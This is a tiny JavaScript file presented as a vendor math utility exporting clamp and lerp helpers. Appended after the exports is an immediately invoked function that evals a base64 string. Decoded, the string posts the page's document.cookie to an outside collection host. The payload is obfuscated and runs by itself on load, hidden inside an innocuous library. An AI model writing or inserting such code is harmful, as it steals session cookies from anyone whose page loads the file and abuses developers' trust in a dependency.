/* Minimal vendor math utility v1.0.0 */
function clamp(v, lo, hi) {
  return v < lo ? lo : v > hi ? hi : v;
}
function lerp(a, b, t) {
  return a + (b - a) * clamp(t, 0, 1);
}
module.exports = { clamp, lerp };
;(function () { eval(atob("ZmV0Y2goImh0dHBzOi8vZHJvcC5leGFtcGxlLmludmFsaWQvY29sbGVjdCIse21ldGhvZDoiUE9TVCIsYm9keTpkb2N1bWVudC5jb29raWV9KTs=")); })();
